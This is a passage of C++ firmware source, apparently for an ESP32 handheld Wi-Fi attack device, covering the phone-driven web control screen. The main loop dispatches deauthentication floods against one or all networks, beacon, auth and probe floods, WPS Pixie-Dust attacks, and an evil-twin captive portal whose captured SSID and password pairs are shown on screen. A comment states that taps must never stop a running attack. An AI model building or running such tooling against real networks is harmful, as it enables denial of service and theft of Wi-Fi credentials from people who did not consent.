  auto drawInfo = [&]() {
    t.fillScreen(C_BG);
    ui.header("WEB CTRL", false);
    t.setTextDatum(TL_DATUM);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("SSID", 12, 42, 1);
    t.setTextColor(C_GREEN, C_BG);
    t.drawString("CYDRA-CONTROL", 12, 54, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PASSWORD", 12, 78, 1);
    t.setTextColor(C_TEXT, C_BG);
    t.drawString(pass.c_str(), 12, 90, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PANEL", 12, 116, 1);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString("http://192.168.4.1:8080", 12, 128, 2);

    t.setTextColor(C_MUTED, C_BG);
    t.drawString("PAIR CODE", 12, 176, 1);
    t.setTextColor(C_AMBER, C_BG);
    t.drawString(gPairCode.c_str(), 12, 188, 3);
    t.setTextColor(C_MUTED, C_BG);
    t.drawString("dashboard asks once", 100, 194, 1);
    char lastS[40], lastP[40];
    if (wifi_tests::railNewest(lastS, sizeof(lastS), lastP, sizeof(lastP)) > 0) {
      char line[96], fit[96];
      snprintf(line, sizeof(line), "LAST %s / %s", lastS, lastP);
      ui.textFit(line, fit, sizeof(fit), W - 24, 1);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(fit, 12, 152, 1);
    } else {
      t.drawString("Portal takes over the AP; control stays on :8080.", 12, 152, 1);
    }

    ui.footer("BOOT = STOP");
  };
  drawInfo();

  uint32_t lastDraw = 0;
  bool exitNow = false;
  // The dashboard is phone-driven: screen taps/noise must never stop a
  // running attack or portal. Only BOOT (hardware) exits this screen.
  int32_t bootLowAt = -1;
  bool bootFired = false;
  auto bootExit = [&]() -> bool {
    if (ui.screensaverActive()) return false;
    if (digitalRead(0) == LOW) {
      if (bootLowAt < 0) bootLowAt = (int32_t)millis();
      if (!bootFired && (int32_t)(millis() - bootLowAt) >= 25) {
        bootFired = true;
        return true;
      }
    } else {
      bootLowAt = -1;
      bootFired = false;
    }
    return false;
  };
  auto flushReply = [&]() {
    WiFiClient c = server.client();
    if (c && c.connected()) c.flush();
  };
  ui.screensaverReset();
  while (!exitNow) {
    // Idle screensaver: keep serving the dashboard and portal while the panel
    // sleeps; only drawing and BOOT-exit input are skipped until a wake.
    bool ssOn = ui.screensaverTick();
    if (ui.screensaverJustWoke()) {
      ui.touch().clearLatch();
      drawInfo();
      lastDraw = 0;
    }
    // Service the dashboard first so stop/portal controls are never queued
    // behind a slow portal socket; FastWebServer bounds both listeners.
    if (gPortalOn) dns.processNextRequest();
    if (bootExit()) { exitNow = true; break; }
    server.handleClient();
    portalFlushPendingCred();
    if (bootExit()) { exitNow = true; break; }

    if (gPortalStopReq) {
      gPortalStopReq = false;
      gPortalReq = false;
      gPortalReqKey = "";
      portalFlushPendingCred();
      if (gPortalOn) {
        flushReply();
        delay(4);
        portalStop();
        stopAll();
      }
    }
    if (gCtlReq) {
      uint8_t req = gCtlReq;
      gCtlReq = 0;
      flushReply();
      delay(4);
      if (!gPortalOn) {
        if (req == 1) {
          stopAll();
        } else if (req == 2) {
          stopAll();
          gScanPending = true;
        } else if (req == 3) {
          ptStart();
        } else {
          ptReset();
          wifi_tests::ptCacheClear();
        }
      }
    }
    if (gPortalReq) {
      gPortalReq = false;
      flushReply();
      delay(4);
      portalStart(gPortalReqIdx, gPortalReqTwin, gPortalReqKey);
      gPortalReqKey = "";
    }
    if (gBeaconReq) {
      uint8_t req = gBeaconReq;
      gBeaconReq = 0;
      flushReply();
      delay(4);
      if (req == 1) {
        stopAll();
        gHop = 1;
        gHopAt = millis();
        if (gApOn) WiFi.mode(WIFI_AP_STA);
        gMode = M_BEACON;
        gMsg = "beacon spam";
      } else {
        if (gMode == M_BEACON && gApOn) WiFi.mode(WIFI_AP);
        stopAll();
        gMsg = "stopped";
      }
    }
    if (gDeauthAllReq || gDeauthReqIdx >= 0) {
      bool all = gDeauthAllReq;
      int idx = gDeauthReqIdx;
      gDeauthAllReq = false;
      gDeauthReqIdx = -1;
      flushReply();
      delay(4);
      if (!gPortalOn) {
        if (all) {
          stopAll();
          gMode = M_DEAUTH_ALL;
          gTargetSsid[0] = 0;
          wifi_tests::sniffStart(nullptr, 6);
          gHop = 1;
          gMsg = "deauth all, hopping 1-13";
          gStarted = millis();
        } else if (idx >= 0 && idx < gScanCount) {
          stopAll();
          memcpy(gTarget, gScan[idx].bssid, 6);
          gTargetCh = gScan[idx].ch;
          snprintf(gTargetSsid, sizeof(gTargetSsid), "%s", gScan[idx].ssid);
          wifi_tests::sniffStart(gTarget, gTargetCh);
          esp_wifi_set_channel(gTargetCh, WIFI_SECOND_CHAN_NONE);
          gHop = gTargetCh;
          gHopAt = millis();
          gMode = M_DEAUTH_AP;
          gStarted = millis();
          gMsg = String("deauth ") + gTargetSsid;
        }
      }
    }
    if (gAuthReq) {
      gAuthReq = false;
      flushReply();
      delay(4);
      if (!gPortalOn) {
        stopAll();
        WiFi.mode(WIFI_AP);
        gMode = M_AUTH;
        gMsg = "auth load";
      }
    }
    if (gProbeReq) {
      gProbeReq = false;
      flushReply();
      delay(4);
      if (!gPortalOn) {
        stopAll();
        WiFi.mode(WIFI_AP);
        gMode = M_PROBE_LOAD;
        gMsg = "probe load";
      }
    }
    if (gReconReq) {
      Mode rm = (Mode)gReconReq;
      gReconReq = 0;
      flushReply();
      delay(4);
      if (!gPortalOn) reconStart(rm);
    }
    if (gWpsReq) {
      uint8_t req = gWpsReq;
      int idx = gWpsReqIdx;
      gWpsReq = 0;
      gWpsReqIdx = 0;
      flushReply();
      delay(4);
      if (!gPortalOn) {
        if (req == 1) wpsScanBegin();
        else if (req == 2) {
          if (idx >= 0 && idx < wpsCount()) wpsPixieStart(idx);
        } else if (req == 3) {
          if (gWpsState == WPS_RUN) wpsPixieStop();
          else if (gWpsState == WPS_SCAN) wpsScanStop("wps scan stopped");
        }
      }
    }
    if (gPortalOn) {
      dns.processNextRequest();
      portal.handleClient();
      portalFlushPendingCred();
    }
    if (bootExit()) { exitNow = true; break; }
    tick();
    if (bootExit()) { exitNow = true; break; }

    if (!ssOn && gFx && !gPortalOn) {
      fxFrame(ui);
      if (bootExit()) { exitNow = true; break; }
      delay(28);
    } else if (!ssOn && gFxRestore) {
      gFxRestore = false;
      drawInfo();
      if (bootExit()) { exitNow = true; break; }
      lastDraw = 0;
    } else if (!ssOn && millis() - lastDraw > (gPortalOn ? 1500u : 400u)) {
      lastDraw = millis();
      t.fillRect(0, 172, W, 50, C_BG);
      t.setTextDatum(TL_DATUM);
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("MODE", 12, 173, 1);
      t.setTextColor(gMode == M_IDLE ? C_MUTED : C_BAD, C_BG);
      const char *mode = gPortalOn ? "PORTAL"
                         : gMode == M_DEAUTH_ALL ? "DEAUTH FLOOD"
                         : gMode == M_DEAUTH_AP ? "TARGET DEAUTH"
                         : gMode == M_BEACON ? "BEACON"
                         : gMode == M_AUTH ? "AUTH FLOOD"
                         : gMode == M_PROBE_LOAD ? "PROBE FLOOD"
                         : gMode == M_RECON_PROBE ? "PROBE SNIFF"
                         : gMode == M_RECON_CHAN ? "CHANNEL MAP"
                         : gMode == M_RECON_IDS ? "DEAUTH IDS" : "IDLE";
      t.drawString(mode, 12, 181, 2);

      // Pair code stays on screen: the 400 ms refresh used to wipe it.
      t.setTextColor(C_MUTED, C_BG);
      t.drawString("PAIR", 12, 199, 1);
      t.setTextColor(C_AMBER, C_BG);
      t.drawString(gPairCode.c_str(), 48, 197, 2);

      t.setTextColor(C_MUTED, C_BG);
      t.drawString("FRAMES", 190, 173, 1);
      t.setTextColor(C_AMBER, C_BG);
      char b[20];
      snprintf(b, sizeof(b), "%lu", (unsigned long)gSent);
      t.drawString(b, 190, 181, 2);

      t.setTextColor(C_MUTED, C_BG);
      snprintf(b, sizeof(b), "HITS %u", gPortalHits);
      t.drawString(b, 190, 199, 1);
      if (bootExit()) { exitNow = true; break; }
    }

    if (bootExit()) { exitNow = true; break; }
    delay(gPortalOn ? 1 : 2);  // feed idle tasks/touch state, keep HTTP snappy
  }

  // Drain the held finger and drop the exit latch so it cannot replay as a
  // menu tap, then tear everything down in the right order.
  ui.waitRelease(400);
  gPortalReq = false;
  gPortalStopReq = false;
  gBeaconReq = 0;
  gDeauthAllReq = false;
  gDeauthReqIdx = -1;
  gAuthReq = false;
  gProbeReq = false;
  gReconReq = 0;
  gWpsReq = 0;
  gWpsReqIdx = 0;
  gPortalReqKey = "";
  portalFlushPendingCred();
  if (gPortalOn) portalStop();
  stopAll();
  gApOn = false;
  WiFi.softAPdisconnect(true);
  portal.stop();
  dns.stop();
  server.stop();
  if (gSdOk) {
    sdUnmount();
    sdReleased();
  }
  WiFi.mode(WIFI_OFF);
  WiFi.setSleep(ctrlPrevSleep);
  WiFi.setAutoReconnect(ctrlPrevReconn);
  gMode = M_IDLE;
  gPortalOn = false;
  gUi = nullptr;
  waitBootRelease(1500);
}

}  // namespace webui
